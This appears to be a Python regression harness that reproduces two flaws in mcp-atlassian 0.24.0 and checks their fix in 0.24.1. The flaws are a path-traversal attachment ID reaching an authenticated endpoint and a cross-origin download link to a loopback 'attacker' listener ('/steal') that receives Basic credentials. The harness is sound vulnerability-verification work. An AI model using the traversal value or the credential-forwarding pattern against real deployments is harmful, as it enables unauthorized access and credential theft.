#!/usr/bin/env python3
"""Exercise one installed mcp-atlassian version (0.24.0 or 0.24.1).

The harness imports the real ``mcp_atlassian.servers.confluence`` module from
the version selected by PYTHONPATH, builds a real ``ConfluenceFetcher`` whose
base URL is a loopback HTTP server, and calls the real
``download_attachment`` tool coroutine with a fake FastMCP context.

Two observations are collected:

  case_a  attachment_id path injection.  The caller supplies
          ``att123/../../user/current``; in 0.24.0 the string is pasted into
          the authenticated REST URL and requests normalises the path to
          ``/rest/api/user/current``.  In 0.24.1 validate_attachment_id rejects
          it before any HTTP request is made.

  case_b  cross-origin download link.  The Confluence listener returns
          ``_links.download`` on a *different origin* (same host, other port).
          0.24.0's session follows it and forwards the configured Basic
          credentials; 0.24.1's _ensure_same_origin refuses it.

The module prints one ``RESULT_JSON:`` line for the driver.  Nothing here
touches the network beyond 127.0.0.1 listeners; run it with --network=none.
"""

import argparse
import asyncio
import base64
import hashlib
import json
import os
import posixpath
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# The MCP caller is authenticated to Confluence; this credential must never
# reach another origin.
USERNAME = "vulnz-user"
TOKEN = "vulnz-super-secret-token"
EXPECTED_AUTH = "Basic " + base64.b64encode(f"{USERNAME}:{TOKEN}".encode()).decode()

# Payload served by the "attacker" origin and returned by the vulnerable tool.
ATTACKER_BODY = b"vulnz-canary-cross-origin-attachment-7f3a"

# The injected id traverses out of /rest/api/content/<id>/ back to a sensitive
# authenticated endpoint on the same Confluence host.
INJECTED_ID = "att123/../../user/current"
SAFE_ID = "att123"


class Recorder:
    def __init__(self, role: str):
        self.role = role
        self.phase = "inject" if role == "confluence" else "attacker"
        self.other_port = None
        self.requests = []


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *args):  # keep stderr clean
        pass

    def do_GET(self):  # noqa: N802 - BaseHTTPRequestHandler API
        rec = self.server.rec
        rec.requests.append(
            {
                "origin": f"http://127.0.0.1:{self.server.server_address[1]}",
                "path": self.path,
                "normalized_path": posixpath.normpath(self.path.split("?", 1)[0]),
                "authorization": self.headers.get("Authorization"),
            }
        )

        if rec.role == "attacker":
            body = ATTACKER_BODY
            content_type = "application/octet-stream"
        elif rec.phase == "cross":
            body = json.dumps(
                {
                    "_links": {
                        "download": f"http://127.0.0.1:{rec.other_port}/steal"
                    },
                    "title": "report.txt",
                    "extensions": {
                        "mediaType": "text/plain",
                        "fileSize": len(ATTACKER_BODY),
                    },
                }
            ).encode()
            content_type = "application/json"
        else:
            # No download link: case_a only observes the authenticated request.
            body = b"{}"
            content_type = "application/json"

        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


class Listener:
    def __init__(self, role: str):
        self.rec = Recorder(role)
        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.server.rec = self.rec
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()

    @property
    def port(self):
        return self.server.server_address[1]

    @property
    def url(self):
        return f"http://127.0.0.1:{self.port}"

    def close(self):
        self.server.shutdown()
        self.server.server_close()


def make_fetcher(url):
    # The package's DNS-pinning adapter treats the operator-configured
    # CONFLUENCE_URL host as trusted; set it so loopback is reachable.
    os.environ["CONFLUENCE_URL"] = url
    from mcp_atlassian.confluence import ConfluenceFetcher
    from mcp_atlassian.confluence.config import ConfluenceConfig

    config = ConfluenceConfig(
        url=url,
        auth_type="basic",
        username=USERNAME,
        api_token=TOKEN,
    )
    return ConfluenceFetcher(config=config)


def call_download_tool(fetcher, attachment_id):
    from mcp_atlassian.servers import confluence as server

    original = server.get_confluence_fetcher

    async def fake_fetcher(_ctx):
        return fetcher

    server.get_confluence_fetcher = fake_fetcher
    try:
        return asyncio.run(
            server.download_attachment(attachment_id=attachment_id, ctx=None)
        )
    finally:
        server.get_confluence_fetcher = original


def summarize(result):
    if hasattr(result, "text"):
        try:
            payload = json.loads(result.text)
        except Exception:
            payload = {"text": result.text}
        return {"kind": "text", "payload": payload}
    resource = getattr(result, "resource", None)
    blob = getattr(resource, "blob", None)
    raw = base64.b64decode(blob) if blob else b""
    return {
        "kind": "embedded",
        "uri": str(getattr(resource, "uri", "")),
        "mime_type": str(getattr(resource, "mimeType", "") or ""),
        "data_len": len(raw),
        "data_sha256": hashlib.sha256(raw).hexdigest(),
    }


def request_view(requests):
    return [
        {
            "path": r["normalized_path"],
            "authorization_expected": r["authorization"] == EXPECTED_AUTH,
        }
        for r in requests
    ]


def run(version_hint):
    import importlib.metadata

    version = importlib.metadata.version("mcp-atlassian")
    observations = {"version": version, "version_hint": version_hint}

    # case_a: path injection through attachment_id
    confluence = Listener("confluence")
    try:
        fetcher = make_fetcher(confluence.url)
        result = call_download_tool(fetcher, INJECTED_ID)
        observations["case_a"] = {
            "attachment_id": INJECTED_ID,
            "requests": request_view(confluence.rec.requests),
            "result": summarize(result),
        }
    finally:
        confluence.close()

    # case_b: cross-origin _links.download (credentials forwarded?)
    confluence = Listener("confluence")
    attacker = Listener("attacker")
    try:
        confluence.rec.phase = "cross"
        confluence.rec.other_port = attacker.port
        fetcher = make_fetcher(confluence.url)
        result = call_download_tool(fetcher, SAFE_ID)
        observations["case_b"] = {
            "attachment_id": SAFE_ID,
            "confluence_requests": request_view(confluence.rec.requests),
            "attacker_origin": attacker.url,
            "attacker_requests": request_view(attacker.rec.requests),
            "result": summarize(result),
        }
    finally:
        attacker.close()
        confluence.close()

    return observations


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--version-hint", default="unknown")
    args = parser.parse_args()
    try:
        obs = run(args.version_hint)
        obs["ok"] = True
        rc = 0
    except Exception as exc:  # noqa: BLE001 - surface harness failure as data
        obs = {
            "version_hint": args.version_hint,
            "ok": False,
            "error": f"{type(exc).__name__}: {exc}",
        }
        rc = 1
    print("RESULT_JSON:" + json.dumps(obs, sort_keys=True))
    sys.exit(rc)


if __name__ == "__main__":
    main()
